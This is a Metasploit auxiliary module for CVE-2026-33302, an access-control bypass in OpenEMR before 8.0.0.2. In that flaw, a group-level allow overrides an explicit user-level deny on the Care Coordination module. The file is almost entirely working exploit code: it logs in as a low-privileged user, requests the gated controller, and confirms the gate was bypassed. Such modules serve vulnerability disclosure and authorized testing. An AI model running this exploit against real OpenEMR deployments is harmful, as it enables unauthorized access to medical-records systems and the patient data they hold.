##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.2 Module ACL zhAclCheck Allow-Over-Deny Bypass',
        'Description' => %q{
          Broken access control (CWE-285) in the OpenEMR module-ACL function
          AclMain::zhAclCheck() prior to 8.0.0.2. zhAclCheck() only counts "allow" rows -
          module_acl_user_settings.allowed=1 and module_acl_group_settings.allowed=1 - and
          returns true if EITHER is present. It never consults deny rows (allowed=0). As a
          result an explicit user-level DENY on a module ACL section is silently ignored
          whenever any group the user belongs to has an allow for that section: the allow
          wins over the deny. The Zend "Care Coordination" module gates its controller
          dispatch on zhAclCheck($userId,'send_to_hie') (interface/modules/zend_modules/
          module/Carecoordination/Module.php), echoing "Not Authorized" and exiting when it
          returns false (unless the user is admin/super). This module authenticates as a
          low-privileged, non-admin user who has an explicit user-level DENY for the
          send_to_hie section while belonging to a group that is allowed it, requests the
          Care Coordination controller, and confirms the dispatch gate is passed (the CCDA
          module renders) even though the deny should block it. The 8.0.0.2 fix (precedence
          user-deny > user-allow > group-deny > group-allow) correctly returns "Not
          Authorized". The operator seeds the module ACL rows (the send_to_hie section, the
          group allow, and the explicit user deny) - exactly the configuration a real
          deployment creates when it both grants a role the permission and denies one user.
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-33302']],
        'DisclosureDate' => '2026-03-01',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'Low-priv, non-admin user with a group allow AND an explicit user deny on send_to_hie', 'clinician']),
        OptString.new('PASSWORD', [true, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptString.new('ZENDPATH', [true, 'Care Coordination zend controller path gated by zhAclCheck(send_to_hie)', 'encountermanager'])
      ]
    )
  end

  def run
    cookie = do_login
    return if cookie.nil?

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'modules', 'zend_modules', 'public', datastore['ZENDPATH']),
      'cookie' => cookie
    )
    unless res
      print_error('No response from the Care Coordination controller')
      return
    end

    body = res.body.to_s
    denied = body.include?('Not Authorized')
    # The dispatch gate echoes exactly "Not Authorized" and exits when zhAclCheck fails.
    # When it passes, the controller proceeds: it either renders the CCDA module layout
    # (a longer body, possibly a downstream 500 within the module) or 302-redirects to
    # another Care Coordination controller. Either way the gate was passed.
    redirected = (300..399).include?(res.code.to_i)
    gate_passed = !denied && (redirected || body.length > 50)
    ccda_marker = body.include?('CCDA') || body.downcase.include?('carecoordination')

    print_status("GET .../zend_modules/public/#{datastore['ZENDPATH']} -> HTTP #{res.code}, len=#{body.length}")
    print_status("dispatch gate passed=#{gate_passed} (Not Authorized present=#{denied}), ccda_content=#{ccda_marker}")

    if gate_passed
      print_good("CVE-2026-33302 confirmed - the low-priv user '#{datastore['USERNAME']}' has an EXPLICIT " \
                 "user-level DENY on the send_to_hie module ACL section, yet zhAclCheck() returned allowed " \
                 "(its group allow overrode the user deny) and the Care Coordination dispatch gate was " \
                 "passed. Allow-over-deny broken access control. The 8.0.0.2 fix honors the user deny and " \
                 "returns 'Not Authorized'.")
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: 'zhAclCheck allow-over-deny: user with explicit deny passed the module ACL gate')
    else
      print_error('Not confirmed (got "Not Authorized" - the deny was honored: build patched, or the ' \
                  'send_to_hie allow/deny fixture is not seeded for this user)')
    end
  end

  def do_login
    site = datastore['SITE']
    print_status("Authenticating as low-priv user #{datastore['USERNAME']}...")
    res = send_request_cgi('method' => 'GET',
                           'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'login', 'login.php'),
                           'vars_get' => { 'site' => site })
    cookie = res ? res.get_cookies : ''
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'main', 'main_screen.php'),
      'cookie' => cookie,
      'vars_get' => { 'auth' => 'login', 'site' => site },
      'vars_post' => {
        'new_login_session_management' => '1', 'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'], 'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response from login')
      return nil
    end
    loc = res.headers['Location'].to_s
    unless loc.include?('token_main')
      print_error('Login failed (no token_main redirect)')
      return nil
    end
    nc = res.get_cookies
    cookie = nc unless nc.to_s.empty?
    fin = loc.start_with?('http') ? URI.parse(loc).request_uri : loc
    res = send_request_cgi('method' => 'GET', 'uri' => fin, 'cookie' => cookie)
    if res
      nc = res.get_cookies
      cookie = nc unless nc.to_s.empty?
    end
    print_good('Authentication successful')
    cookie
  end
end
